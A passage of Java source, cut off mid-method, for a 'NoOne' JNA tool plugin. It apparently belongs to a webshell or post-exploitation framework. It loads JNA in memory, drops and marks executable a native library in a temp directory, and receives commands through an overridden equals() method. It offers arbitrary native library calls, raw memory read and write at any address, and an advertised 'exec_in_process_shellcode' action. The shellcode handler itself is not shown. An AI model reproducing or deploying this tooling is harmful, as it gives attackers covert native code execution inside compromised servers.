import java.io.BufferedReader;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

/**
 * NoOne JNA tool provider plugin (java.code_exec.jna.adapter v1.0.0) backing java.jna v1.0.0
 * and Phase 4a shared library invocation / Phase 4b optional in_process shellcode.
 *
 * Zero compile-time JNA dependency: loads the single-platform slimmed JNA 5.13.0 JAR bytes
 * directly in memory via defineClass, extracts jnidispatch into a verified writable non-noexec
 * staging directory, and accesses com.sun.jna.* purely via reflection.
 *
 * IMPORTANT: Never inserts Float or Double objects into NTLV output Maps (always serializes
 * floating-point results as String + optional IEEE-754 bits as Long).
 *
 * Single top-level class, Java 1.5 compatible (major 49.0), zero inner/anonymous classes.
 */
public final class JavaCodeExecJnaAdapterPlugin extends ClassLoader {

    private static final long MAX_SINGLE_ALLOC_BYTES = 16L * 1024L * 1024L;
    private static final long MAX_TOTAL_ALLOC_BYTES = 64L * 1024L * 1024L;
    private static final int MAX_MEMORY_READ_BYTES = 128 * 1024;
    private static final String HEX = "0123456789abcdef";

    // Dispatcher role
    private volatile Object hostRef;
    private volatile boolean installed;
    private volatile String platformId;
    private volatile String jnaVersion;
    private volatile String stagingDirPath;
    private volatile File extractDir;
    private volatile JavaCodeExecJnaAdapterPlugin jnaLoader;
    private volatile Class clsNative;
    private volatile Class clsNativeLibrary;
    private volatile Class clsFunction;
    private volatile Class clsPointer;
    private volatile Class clsMemory;
    private volatile Class clsWString;
    private final Map libs;      // lib_id -> NativeLibrary
    private final Map libNames;  // lib_id -> String
    private final Map funcs;     // fn_id -> Object[]{Function, lib_id, symbol}
    private final Map mems;      // mem_id / str_id -> Object[]{Memory, Long size, String kind}
    private long totalAllocated;

    // ClassLoader role
    private final Map jarClasses;   // fqcn -> byte[]
    private final Map jarResources; // path -> byte[]

    public JavaCodeExecJnaAdapterPlugin() {
        super();
        this.libs = new LinkedHashMap();
        this.libNames = new LinkedHashMap();
        this.funcs = new LinkedHashMap();
        this.mems = new LinkedHashMap();
        this.jarClasses = null;
        this.jarResources = null;
        this.platformId = "";
        this.jnaVersion = "";
        this.stagingDirPath = "";
    }

    private JavaCodeExecJnaAdapterPlugin(ClassLoader parent, Map jarClasses, Map jarResources) {
        super(parent);
        this.libs = null;
        this.libNames = null;
        this.funcs = null;
        this.mems = null;
        this.jarClasses = jarClasses;
        this.jarResources = jarResources;
    }

    protected Class findClass(String name) throws ClassNotFoundException {
        if (jarClasses != null) {
            byte[] b = (byte[]) jarClasses.get(name);
            if (b != null) return defineClass(name, b, 0, b.length);
        }
        throw new ClassNotFoundException(name);
    }

    public java.io.InputStream getResourceAsStream(String name) {
        if (jarResources != null && name != null) {
            String clean = name;
            while (clean.startsWith("/")) clean = clean.substring(1);
            byte[] b = (byte[]) jarResources.get(clean);
            if (b != null) return new ByteArrayInputStream(b);
        }
        return super.getResourceAsStream(name);
    }

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) return false;
        String cmd = (String) ctx[0];
        if ("host_bind".equals(cmd)) {
            if (ctx.length >= 2) this.hostRef = ctx[1];
            return true;
        }
        if ("close".equals(cmd) || "tool_close".equals(cmd)) {
            forceTeardown();
            return true;
        }
        if ("tool_describe".equals(cmd) && ctx.length >= 2 && ctx[1] instanceof Map) {
            Map out = (Map) ctx[1];
            out.put("ok", "1");
            out.put("tool_id", "jna");
            out.put("version", "1.0.0");
            out.put("installed", installed ? "1" : "0");
            out.put("jna_version", jnaVersion);
            out.put("platform_id", platformId);
            out.put("actions", "status,load_library,get_function,invoke,alloc,alloc_string,read_memory,write_memory,read_string,write_string,free,release_library,list_handles,exec_in_process_shellcode");
            return true;
        }
        if ("tool_init".equals(cmd) && ctx.length >= 4 && ctx[3] instanceof Map) {
            Map out = (Map) ctx[3];
            if (!installed) {
                setErr(out, "jna_not_installed", "JNA tool provider is not installed");
                return false;
            }
            out.put("ok", "1");
            return true;
        }
        if ("tool_call".equals(cmd) && ctx.length >= 6 && ctx[4] instanceof Map && ctx[5] instanceof Map) {
            String subAction = String.valueOf(ctx[3]);
            Map callArgs = new LinkedHashMap((Map) ctx[4]);
            callArgs.put("action", subAction);
            runExec(callArgs, (Map) ctx[5]);
            return true;
        }
        if ("tool_release_lease".equals(cmd) && ctx.length >= 3 && ctx[2] instanceof List) {
            releaseOwnedHandles((List) ctx[2]);
            return true;
        }
        if ("exec".equals(cmd) && ctx.length >= 3 && ctx[1] instanceof Map && ctx[2] instanceof Map) {
            runExec((Map) ctx[1], (Map) ctx[2]);
            return true;
        }
        return false;
    }

    private void runExec(Map args, Map out) {
        long started = System.currentTimeMillis();
        try {
            String action = argString(args, "action", "status").trim().toLowerCase();
            if ("status".equals(action)) {
                fillStatus(out);
                return;
            }
            if ("install".equals(action)) {
                handleInstall(args, out);
                return;
            }
            if ("uninstall".equals(action)) {
                handleUninstall(args, out);
                return;
            }
            if (!installed) {
                setErr(out, "jna_not_installed", "JNA runtime is not installed; call install first");
                return;
            }
            if ("load_library".equals(action)) {
                handleLoadLibrary(args, out);
                return;
            }
            if ("get_function".equals(action)) {
                handleGetFunction(args, out);
                return;
            }
            if ("invoke".equals(action)) {
                handleInvoke(args, out);
                return;
            }
            if ("alloc".equals(action)) {
                handleAlloc(args, out, false);
                return;
            }
            if ("alloc_string".equals(action)) {
                handleAlloc(args, out, true);
                return;
            }
            if ("read_memory".equals(action)) {
                handleReadMemory(args, out);
                return;
            }
            if ("write_memory".equals(action)) {
                handleWriteMemory(args, out);
                return;
            }
            if ("read_string".equals(action)) {
                handleReadString(args, out);
                return;
            }
            if ("write_string".equals(action)) {
                handleWriteString(args, out);
                return;
            }
            if ("free".equals(action)) {
                handleFree(args, out);
                return;
            }
            if ("release_library".equals(action)) {
                handleReleaseLibrary(args, out);
                return;
            }
            if ("list_handles".equals(action)) {
                handleListHandles(out);
                return;
            }
            if ("exec_in_process_shellcode".equals(action)) {
                handleInProcessShellcode(args, out);
                return;
            }
            setErr(out, "invalid_action", "unsupported jna action: " + action);
        } catch (InvocationTargetException ite) {
            Throwable cause = ite.getCause() != null ? ite.getCause() : ite;
            setErr(out, "jna_error", cause.getClass().getName() + ": " + String.valueOf(cause.getMessage()));
        } catch (Throwable t) {
            setErr(out, "jna_error", t.getClass().getName() + ": " + String.valueOf(t.getMessage()));
        } finally {
            if (!out.containsKey("duration_ms")) {
                out.put("duration_ms", String.valueOf(System.currentTimeMillis() - started));
            }
        }
    }

    private void fillStatus(Map out) {
        int libCnt, fnCnt, memCnt;
        long allocBytes;
        synchronized (this) {
            libCnt = libs.size();
            fnCnt = funcs.size();
            memCnt = mems.size();
            allocBytes = totalAllocated;
        }
        int leases = 0;
        Object host = hostRef;
        if (host != null) {
            Object[] holder = new Object[1];
            try {
                if (host.equals(new Object[]{"tool_active_leases", "jna", holder}) && holder[0] instanceof Integer) {
                    leases = ((Integer) holder[0]).intValue();
                }
            } catch (Throwable ignored) {}
        }
        out.put("ok", "1");
        out.put("installed", installed ? "1" : "0");
        out.put("status", installed ? "installed" : "not_installed");
        out.put("jna_version", jnaVersion);
        out.put("platform_id", platformId);
        out.put("staging_dir", stagingDirPath);
        out.put("extract_dir", extractDir != null ? extractDir.getAbsolutePath() : "");
        out.put("library_count", String.valueOf(libCnt));
        out.put("function_count", String.valueOf(fnCnt));
        out.put("memory_count", String.valueOf(memCnt));
        out.put("total_handles", String.valueOf(libCnt + fnCnt + memCnt));
        out.put("total_allocated_bytes", String.valueOf(allocBytes));
        out.put("max_single_alloc_bytes", String.valueOf(MAX_SINGLE_ALLOC_BYTES));
        out.put("max_total_alloc_bytes", String.valueOf(MAX_TOTAL_ALLOC_BYTES));
        out.put("active_leases", String.valueOf(leases));
    }

    private synchronized void handleInstall(Map args, Map out) throws Exception {
        String uploadId = argString(args, "upload_id", "").trim();
        Object host = hostRef;
        if (installed) {
            if (uploadId.length() > 0 && host != null) {
                try {
                    host.equals(new Object[]{"take_upload", uploadId, new Object[1]});
                } catch (Throwable ignored) {}
            }
            String reqStaging = argString(args, "staging_dir", "").trim();
            if (reqStaging.length() > 0 && extractDir != null) {
                boolean insideRequested;
                try {
                    String reqBase = new File(reqStaging).getCanonicalPath();
                    String curPath = extractDir.getCanonicalPath();
                    insideRequested = curPath.equals(reqBase) || curPath.startsWith(reqBase + File.separator);
                } catch (Throwable t) {
                    insideRequested = false;
                }
                if (!insideRequested) {
                    setErr(out, "handle_in_use", "JNA runtime is already installed in another staging directory; uninstall first");
                    return;
                }
            }
            fillStatus(out);
            out.put("already_installed", "1");
            return;
        }
        int major = parseTargetMajor(System.getProperty("java.class.version", "52.0"));
        if (major < 50) {
            setErr(out, "class_version_unsupported", "JNA 5.13.0 requires Java 6+ (classfile major 50), target is major " + major);
            return;
        }
        byte[] jarBytes = null;
        if (uploadId.length() > 0 && host != null) {
            Object[] holder = new Object[1];
            host.equals(new Object[]{"take_upload", uploadId, holder});
            if (holder[0] instanceof byte[]) jarBytes = (byte[]) holder[0];
        } else if (args.get("jna_jar_bytes") instanceof byte[]) {
            jarBytes = (byte[]) args.get("jna_jar_bytes");
        }
        if (jarBytes == null || jarBytes.length == 0) {
            setErr(out, "invalid_argument", "jna_jar_bytes or upload_id is required to install JNA");
            return;
        }

        String staging = argString(args, "staging_dir", "").trim();
        if (staging.length() == 0) staging = System.getProperty("java.io.tmpdir", "");
        File stagingDir = new File(staging);
        if (!stagingDir.isDirectory() || !probeWritable(stagingDir)) {
            setErr(out, "staging_not_writable", "staging directory is not writable: " + staging);
            return;
        }
        if (isLinuxNoExec(stagingDir)) {
            setErr(out, "staging_noexec", "staging directory is mounted noexec: " + staging);
            return;
        }

        String hostId = "host";
        if (host != null) {
            Object[] hid = new Object[1];
            try { host.equals(new Object[]{"host_id", hid}); } catch (Throwable ignored) {}
            if (hid[0] != null) hostId = String.valueOf(hid[0]);
        }

        Map classes = new LinkedHashMap();
        Map resources = new LinkedHashMap();
        byte[] nativeBytes = null;
        String nativeFileName = null;
        String detectedPlatform = argString(args, "platform_id", "").trim();

        ZipInputStream zis = new ZipInputStream(new ByteArrayInputStream(jarBytes));
        try {
            ZipEntry ze;
            while ((ze = zis.getNextEntry()) != null) {
                if (ze.isDirectory()) continue;
                String name = ze.getName();
                byte[] data = readAllBytes(zis);
                if (name.endsWith(".class")) {
                    String fqcn = name.substring(0, name.length() - 6).replace('/', '.');
                    classes.put(fqcn, data);
                } else {
                    resources.put(name, data);
                    if (name.indexOf("jnidispatch") >= 0) {
                        nativeBytes = data;
                        int slash = name.lastIndexOf('/');
                        nativeFileName = slash >= 0 ? name.substring(slash + 1) : name;
                        if (detectedPlatform.length() == 0 && name.startsWith("com/sun/jna/")) {
                            String rest = name.substring("com/sun/jna/".length());
                            int s2 = rest.indexOf('/');
                            if (s2 > 0) detectedPlatform = rest.substring(0, s2);
                        }
                    }
                }
            }
        } finally {
            zis.close();
        }
        if (nativeBytes == null || nativeFileName == null) {
            setErr(out, "invalid_jna_jar", "slim JNA JAR missing jnidispatch native library");
            return;
        }

        File dir = new File(stagingDir, "noone-jna-" + hostId + "-" + randomHex(3));
        if (!dir.mkdirs() && !dir.isDirectory()) {
            setErr(out, "staging_not_writable", "cannot create JNA extract dir: " + dir.getAbsolutePath());
            return;
        }
        File nativeFile = new File(dir, nativeFileName);
        FileOutputStream fos = new FileOutputStream(nativeFile);
        try {
            fos.write(nativeBytes);
        } finally {
            fos.close();
        }
        // Make readable/executable on Unix (best-effort reflection for Java 5 compat)
        try {
            Method m = File.class.getMethod("setExecutable", new Class[]{Boolean.TYPE, Boolean.TYPE});
            m.invoke(nativeFile, new Object[]{Boolean.TRUE, Boolean.TRUE});
        } catch (Throwable ignored) {}

        if (host != null) {
            try { host.equals(new Object[]{"register_temp_dir", dir}); } catch (Throwable ignored) {}
        }

        JavaCodeExecJnaAdapterPlugin loader = new JavaCodeExecJnaAdapterPlugin(JavaCodeExecJnaAdapterPlugin.class.getClassLoader(), classes, resources);
        String prevBootPath = System.getProperty("jna.boot.library.path");
        String prevTmpDir = System.getProperty("jna.tmpdir");
        String prevNoUnpack = System.getProperty("jna.nounpack");
        try {
            System.setProperty("jna.boot.library.path", dir.getAbsolutePath());
            System.setProperty("jna.tmpdir", dir.getAbsolutePath());
            System.setProperty("jna.nounpack", "true");

            Class nCls = Class.forName("com.sun.jna.Native", true, loader);
            Class nlCls = Class.forName("com.sun.jna.NativeLibrary", true, loader);
            Class fCls = Class.forName("com.sun.jna.Function", true, loader);
            Class pCls = Class.forName("com.sun.jna.Pointer", true, loader);
            Class mCls = Class.forName("com.sun.jna.Memory", true, loader);
            Class wCls = Class.forName("com.sun.jna.WString", true, loader);

            // Force jnidispatch load right now to verify noexec/architecture compatibility
            Method getPtrSize = nCls.getMethod("getNativeSize", new Class[]{Class.class});
            getPtrSize.invoke(null, new Object[]{pCls});

            String ver = "5.13.0";
            try {
                Field vf = nCls.getField("VERSION");
                Object vo = vf.get(null);
                if (vo != null) ver = String.valueOf(vo);
            } catch (Throwable ignored) {}

            this.jnaLoader = loader;
            this.clsNative = nCls;
            this.clsNativeLibrary = nlCls;
            this.clsFunction = fCls;
            this.clsPointer = pCls;
            this.clsMemory = mCls;
            this.clsWString = wCls;
            this.extractDir = dir;
            this.stagingDirPath = stagingDir.getAbsolutePath();
            this.platformId = detectedPlatform;
            this.jnaVersion = ver;
            this.installed = true;

            if (host != null) {
                Map meta = new LinkedHashMap();
                meta.put("status", "installed");
                meta.put("jna_version", ver);
                meta.put("platform_id", detectedPlatform);
                host.equals(new Object[]{"tool_register", "jna", this, meta});
            }
            fillStatus(out);
            out.put("already_installed", "0");
        } catch (Throwable t) {
            deleteRecursive(dir);
            Throwable cause = t instanceof InvocationTargetException && ((InvocationTargetException) t).getCause() != null
                    ? ((InvocationTargetException) t).getCause() : t;
            setErr(out, "jna_install_failed", cause.getClass().getName() + ": " + String.valueOf(cause.getMessage()));
        } finally {
            restoreProp("jna.boot.library.path", prevBootPath);
            restoreProp("jna.tmpdir", prevTmpDir);
            restoreProp("jna.nounpack", prevNoUnpack);
        }
    }

    private void handleUninstall(Map args, Map out) {
        boolean force = isTrue(argString(args, "force", "0"));
        Object host = hostRef;
        if (host != null) {
            Map unregOut = new LinkedHashMap();
            boolean ok = host.equals(new Object[]{"tool_unregister", "jna", Boolean.valueOf(force), unregOut});
            if (!ok) {
                out.putAll(unregOut);
                return;
            }
            if (unregOut.containsKey("reclaimed_leases")) {
                out.put("reclaimed_leases", unregOut.get("reclaimed_leases"));
            }
        }
        forceTeardown();
        out.put("ok", "1");
        out.put("installed", "0");
        out.put("status", "not_installed");
        out.put("uninstalled", "1");
    }

    private synchronized void forceTeardown() {
        for (Iterator it = mems.values().iterator(); it.hasNext();) {
            Object[] rec = (Object[]) it.next();
            try { rec[0].getClass().getMethod("close", new Class[0]).invoke(rec[0], new Object[0]); } catch (Throwable ignored) {}
        }
        mems.clear();
        totalAllocated = 0L;
        funcs.clear();
        for (Iterator it = libs.values().iterator(); it.hasNext();) {
            Object nl = it.next();
            try { nl.getClass().getMethod("dispose", new Class[0]).invoke(nl, new Object[0]); } catch (Throwable ignored) {}
        }
        libs.clear();
        libNames.clear();
        installed = false;
        jnaLoader = null;
        clsNative = null;
        clsNativeLibrary = null;
        clsFunction = null;
        clsPointer = null;
        clsMemory = null;
        clsWString = null;
        if (extractDir != null) {
            deleteRecursive(extractDir);
            extractDir = null;
        }
    }

    private synchronized void releaseOwnedHandles(List owned) {
        if (owned == null) return;
        for (int i = 0; i < owned.size(); i++) {
            String hid = String.valueOf(owned.get(i));
            if (hid.startsWith("mem_") || hid.startsWith("str_")) {
                Object[] rec = (Object[]) mems.remove(hid);
                if (rec != null) {
                    totalAllocated -= ((Long) rec[1]).longValue();
                    if (totalAllocated < 0L) totalAllocated = 0L;
                    try { rec[0].getClass().getMethod("close", new Class[0]).invoke(rec[0], new Object[0]); } catch (Throwable ignored) {}
                }
            } else if (hid.startsWith("fn_")) {
                funcs.remove(hid);
            } else if (hid.startsWith("lib_")) {
                Object nl = libs.remove(hid);
                libNames.remove(hid);
                if (nl != null) {
                    for (Iterator it = funcs.entrySet().iterator(); it.hasNext();) {
                        Map.Entry e = (Map.Entry) it.next();
                        if (hid.equals(String.valueOf(((Object[]) e.getValue())[1]))) {
                            it.remove();
                        }
                    }
                    try { nl.getClass().getMethod("dispose", new Class[0]).invoke(nl, new Object[0]); } catch (Throwable ignored) {}
                }
            }
        }
    }

    // ==================== Library, Function, Invoke ====================

    private void handleLoadLibrary(Map args, Map out) throws Exception {
        String libSpec = argString(args, "library", "").trim();
        if (libSpec.length() == 0) libSpec = argString(args, "name", "").trim();
        if (libSpec.length() == 0) {
            setErr(out, "invalid_argument", "library name or path is required");
            return;
        }
        Object nl;
        if ("process".equalsIgnoreCase(libSpec) || "__process__".equalsIgnoreCase(libSpec)) {
            Method gp = clsNativeLibrary.getMethod("getProcess", new Class[0]);
            nl = gp.invoke(null, new Object[0]);
        } else {
            Method gi = clsNativeLibrary.getMethod("getInstance", new Class[]{String.class});
            nl = gi.invoke(null, new Object[]{libSpec});
        }
        String libId = "lib_" + randomHex(8);
        String resolvedName = libSpec;
        try {
            Object f = clsNativeLibrary.getMethod("getFile", new Class[0]).invoke(nl, new Object[0]);
            if (f instanceof File) resolvedName = ((File) f).getAbsolutePath();
        } catch (Throwable ignored) {}
        synchronized (this) {
            libs.put(libId, nl);
            libNames.put(libId, resolvedName);
        }
        out.put("ok", "1");
        out.put("lib_id", libId);
        out.put("library", libSpec);
        out.put("resolved_path", resolvedName);
    }

    private void handleGetFunction(Map args, Map out) throws Exception {
        String libId = argString(args, "lib_id", "").trim();
        String symbol = argString(args, "symbol", "").trim();
        if (libId.length() == 0 || symbol.length() == 0) {
            setErr(out, "invalid_argument", "lib_id and symbol are required");
            return;
        }
        Object nl;
        synchronized (this) { nl = libs.get(libId); }
        if (nl == null) {
            setErr(out, "handle_not_found", "library handle not found: " + libId);
            return;
        }
        int callFlags = parseInt(argString(args, "call_flags", "0"), 0);
        Object fn;
        if (callFlags != 0) {
            Method gf = clsNativeLibrary.getMethod("getFunction", new Class[]{String.class, Integer.TYPE});
            fn = gf.invoke(nl, new Object[]{symbol, new Integer(callFlags)});
        } else {
            Method gf = clsNativeLibrary.getMethod("getFunction", new Class[]{String.class});
            fn = gf.invoke(nl, new Object[]{symbol});
        }
        long addr = pointerNativeValue(fn);
        String fnId = "fn_" + randomHex(8);
        synchronized (this) {
            funcs.put(fnId, new Object[]{fn, libId, symbol});
        }
        out.put("ok", "1");
        out.put("fn_id", fnId);
        out.put("lib_id", libId);
        out.put("symbol", symbol);
        out.put("address", "0x" + Long.toHexString(addr));
    }

    private void handleInvoke(Map args, Map out) throws Exception {
        String fnId = argString(args, "fn_id", "").trim();
        Object[] fnRec;
        synchronized (this) { fnRec = (Object[]) funcs.get(fnId); }
        if (fnRec == null) {
            setErr(out, "handle_not_found", "function handle not found: " + fnId);
            return;
        }
        Object fn = fnRec[0];
        String retType = argString(args, "return_type", "void").trim().toLowerCase();
        boolean captureLastError = isTrue(argString(args, "capture_last_error", "0"));

        List rawArgs = args.get("native_args") instanceof List ? (List) args.get("native_args") : new ArrayList();
        Object[] jnaArgs = new Object[rawArgs.size()];
        for (int i = 0; i < rawArgs.size(); i++) {
            Object item = rawArgs.get(i);
            if (!(item instanceof Map)) {
                setErr(out, "invalid_argument", "native_args[" + i + "] must be an object with type and value");
                return;
            }
            Map spec = (Map) item;
            String t = argString(spec, "type", "string").trim().toLowerCase();
            Object v = spec.get("value");
            Object conv = convertJnaArg(t, v, out);
            if ("0".equals(argString(out, "ok", "1"))) return;
            jnaArgs[i] = conv;
        }

        if (captureLastError) {
            try { clsNative.getMethod("setLastError", new Class[]{Integer.TYPE}).invoke(null, new Object[]{new Integer(0)}); } catch (Throwable ignored) {}
        }

        Method invokeM = clsFunction.getMethod("invoke", new Class[]{Class.class, Object[].class});
        String resultStr = "void";
        String resultHex = "";
        Object rawBytesOut = null;

        if ("void".equals(retType)) {
            clsFunction.getMethod("invokeVoid", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs});
            resultStr = "void";
        } else if ("int8".equals(retType) || "uint8".equals(retType) || "byte".equals(retType)) {
            Object r = invokeM.invoke(fn, new Object[]{Byte.class, jnaArgs});
            int val = ((Number) r).byteValue();
            if ("uint8".equals(retType)) val &= 0xFF;
            resultStr = String.valueOf(val);
            resultHex = "0x" + Integer.toHexString(val & 0xFF);
        } else if ("int16".equals(retType) || "uint16".equals(retType) || "short".equals(retType)) {
            Object r = invokeM.invoke(fn, new Object[]{Short.class, jnaArgs});
            int val = ((Number) r).shortValue();
            if ("uint16".equals(retType)) val &= 0xFFFF;
            resultStr = String.valueOf(val);
            resultHex = "0x" + Integer.toHexString(val & 0xFFFF);
        } else if ("int32".equals(retType) || "int".equals(retType)) {
            int val = ((Integer) clsFunction.getMethod("invokeInt", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).intValue();
            resultStr = String.valueOf(val);
            resultHex = "0x" + Integer.toHexString(val);
        } else if ("uint32".equals(retType)) {
            int val = ((Integer) clsFunction.getMethod("invokeInt", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).intValue();
            long uval = val & 0xFFFFFFFFL;
            resultStr = String.valueOf(uval);
            resultHex = "0x" + Long.toHexString(uval);
        } else if ("int64".equals(retType) || "long".equals(retType) || "uint64".equals(retType)) {
            long val = ((Long) clsFunction.getMethod("invokeLong", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).longValue();
            resultStr = String.valueOf(val);
            resultHex = "0x" + Long.toHexString(val);
        } else if ("float".equals(retType)) {
            // Serialize as String only (NTLV does not support Float/Double)!
            float val = ((Float) clsFunction.getMethod("invokeFloat", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).floatValue();
            resultStr = Float.toString(val);
            resultHex = "0x" + Integer.toHexString(Float.floatToRawIntBits(val));
        } else if ("double".equals(retType)) {
            double val = ((Double) clsFunction.getMethod("invokeDouble", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).doubleValue();
            resultStr = Double.toString(val);
            resultHex = "0x" + Long.toHexString(Double.doubleToRawLongBits(val));
        } else if ("bool".equals(retType) || "boolean".equals(retType)) {
            int val = ((Integer) clsFunction.getMethod("invokeInt", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).intValue();
            resultStr = val != 0 ? "true" : "false";
        } else if ("string".equals(retType)) {
            Object r = clsFunction.getMethod("invokeString", new Class[]{Object[].class, Boolean.TYPE}).invoke(fn, new Object[]{jnaArgs, Boolean.FALSE});
            resultStr = r == null ? "null" : String.valueOf(r);
        } else if ("wide_string".equals(retType)) {
            Object r = clsFunction.getMethod("invokeString", new Class[]{Object[].class, Boolean.TYPE}).invoke(fn, new Object[]{jnaArgs, Boolean.TRUE});
            resultStr = r == null ? "null" : String.valueOf(r);
        } else if ("pointer".equals(retType)) {
            Object p = clsFunction.getMethod("invokePointer", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs});
            long addr = p == null ? 0L : pointerNativeValue(p);
            resultStr = "0x" + Long.toHexString(addr);
            resultHex = resultStr;
        } else if ("bytes".equals(retType)) {
            Object p = clsFunction.getMethod("invokePointer", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs});
            int retLen = parseInt(argString(args, "return_length", "0"), 0);
            if (p != null && retLen > 0) {
                int capped = Math.min(retLen, MAX_MEMORY_READ_BYTES);
                byte[] buf = (byte[]) clsPointer.getMethod("getByteArray", new Class[]{Long.TYPE, Integer.TYPE}).invoke(p, new Object[]{new Long(0L), new Integer(capped)});
                rawBytesOut = buf;
                resultHex = hexEncode(buf);
                resultStr = resultHex;
            } else {
                resultStr = "";
            }
        } else {
            setErr(out, "invalid_argument", "unsupported return_type: " + retType);
            return;
        }

        out.put("ok", "1");
        out.put("fn_id", fnId);
        out.put("symbol", String.valueOf(fnRec[2]));
        out.put("return_type", retType);
        out.put("result", resultStr);
        if (resultHex.length() > 0) out.put("result_hex", resultHex);
        if (rawBytesOut != null) out.put("result_bytes", rawBytesOut);
        if (captureLastError) {
            try {
                Object le = clsNative.getMethod("getLastError", new Class[0]).invoke(null, new Object[0]);
                out.put("last_error", String.valueOf(le));
            } catch (Throwable ignored) {}
        }
    }

    private Object convertJnaArg(String type, Object val, Map out) throws Exception {
        String s = val == null ? "" : (val instanceof byte[] ? new String((byte[]) val, "UTF-8") : String.valueOf(val));
        if ("null".equals(type)) return null;
        if ("int8".equals(type) || "uint8".equals(type) || "byte".equals(type)) return new Byte((byte) parseLong(s, 0L));
        if ("int16".equals(type) || "uint16".equals(type) || "short".equals(type)) return new Short((short) parseLong(s, 0L));
        if ("int32".equals(type) || "int".equals(type) || "uint32".equals(type)) return new Integer((int) parseLong(s, 0L));
        if ("int64".equals(type) || "long".equals(type) || "uint64".equals(type)) return new Long(parseLong(s, 0L));
        if ("float".equals(type)) return Float.valueOf(s.trim());
        if ("double".equals(type)) return Double.valueOf(s.trim());
        if ("bool".equals(type) || "boolean".equals(type)) return new Integer(isTrue(s) ? 1 : 0);
        if ("string".equals(type)) return s;
        if ("wide_string".equals(type)) {
            return clsWString.getConstructor(new Class[]{String.class}).newInstance(new Object[]{s});
        }
        if ("bytes".equals(type)) {
            if (val instanceof byte[]) return val;
            return decodeBytesFlexible(s);
        }
        if ("pointer".equals(type)) {
            String trimmed = s.trim();
            if (trimmed.length() == 0 || "0".equals(trimmed) || "0x0".equalsIgnoreCase(trimmed) || "null".equalsIgnoreCase(trimmed)) {
                return null;
            }
            if (trimmed.startsWith("mem_") || trimmed.startsWith("str_")) {
                Object[] rec;
                synchronized (this) { rec = (Object[]) mems.get(trimmed); }
                if (rec == null) {
                    setErr(out, "handle_not_found", "memory handle not found: " + trimmed);
                    return null;
                }
                return rec[0];
            }
            long addr = parseLong(trimmed, 0L);
            return clsPointer.getConstructor(new Class[]{Long.TYPE}).newInstance(new Object[]{new Long(addr)});
        }
        setErr(out, "invalid_argument", "unsupported native arg type: " + type);
        return null;
    }

    // ==================== Memory & String Handles ====================

    private void handleAlloc(Map args, Map out, boolean isString) throws Exception {
        long size;
        byte[] initBytes = null;
        boolean wide = isTrue(argString(args, "wide", "0"));
        String initStr = argString(args, "value", "");
        if (isString) {
            byte[] encoded = wide ? initStr.getBytes("UTF-16LE") : utf8Bytes(initStr);
            int nullBytes = wide ? 2 : 1;
            size = encoded.length + nullBytes;
            initBytes = new byte[(int) size];
            System.arraycopy(encoded, 0, initBytes, 0, encoded.length);
        } else {
            size = parseLong(argString(args, "size", "0"), 0L);
            if (size <= 0L) {
                setErr(out, "invalid_argument", "alloc size must be > 0");
                return;
            }
        }
        if (size > MAX_SINGLE_ALLOC_BYTES) {
            setErr(out, "allocation_limit_exceeded", "single allocation " + size + " exceeds 16 MiB limit");
            return;
        }
        synchronized (this) {
            if (totalAllocated + size > MAX_TOTAL_ALLOC_BYTES) {
                setErr(out, "allocation_limit_exceeded", "total host allocations would exceed 64 MiB limit");
                return;
            }
        }
        Constructor ctor = clsMemory.getConstructor(new Class[]{Long.TYPE});
        Object mem = ctor.newInstance(new Object[]{new Long(size)});
        if (initBytes != null) {
            clsMemory.getMethod("write", new Class[]{Long.TYPE, byte[].class, Integer.TYPE, Integer.TYPE})
                    .invoke(mem, new Object[]{new Long(0L), initBytes, new Integer(0), new Integer(initBytes.length)});
        } else {
            clsMemory.getMethod("clear", new Class[0]).invoke(mem, new Object[0]);
        }
        String id = (isString ? "str_" : "mem_") + randomHex(8);
        synchronized (this) {
            mems.put(id, new Object[]{mem, new Long(size), isString ? (wide ? "wide_string" : "string") : "memory"});
            totalAllocated += size;
        }
        long addr = pointerNativeValue(mem);
        out.put("ok", "1");
        out.put(isString ? "str_id" : "mem_id", id);
        out.put("handle_id", id);
        out.put("size", String.valueOf(size));
        out.put("address", "0x" + Long.toHexString(addr));
    }

    private Object resolvePointer(Map args, Map out, long[] maxLenHolder) throws Exception {
        String id = argString(args, "mem_id", "").trim();
        if (id.length() == 0) id = argString(args, "str_id", "").trim();
        if (id.length() == 0) id = argString(args, "handle_id", "").trim();
        if (id.length() > 0) {
            Object[] rec;
            synchronized (this) { rec = (Object[]) mems.get(id); }
            if (rec == null) {
                setErr(out, "handle_not_found", "memory handle not found: " + id);
                return null;
            }
            if (maxLenHolder != null) maxLenHolder[0] = ((Long) rec[1]).longValue();
            return rec[0];
        }
        String addrRaw = argString(args, "address", "").trim();
        if (addrRaw.length() > 0) {
            long addr = parseLong(addrRaw, 0L);
            if (addr == 0L) {
                setErr(out, "invalid_argument", "non-zero address required");
                return null;
            }
            if (maxLenHolder != null) maxLenHolder[0] = MAX_MEMORY_READ_BYTES;
            return clsPointer.getConstructor(new Class[]{Long.TYPE}).newInstance(new Object[]{new Long(addr)});
        }
        setErr(out, "invalid_argument", "mem_id, str_id, or address is required");
        return null;
    }

    private void handleReadMemory(Map args, Map out) throws Exception {
        long[] maxLen = new long[1];
        Object ptr = resolvePointer(args, out, maxLen);
        if (ptr == null) return;
        long offset = parseLong(argString(args, "offset", "0"), 0L);
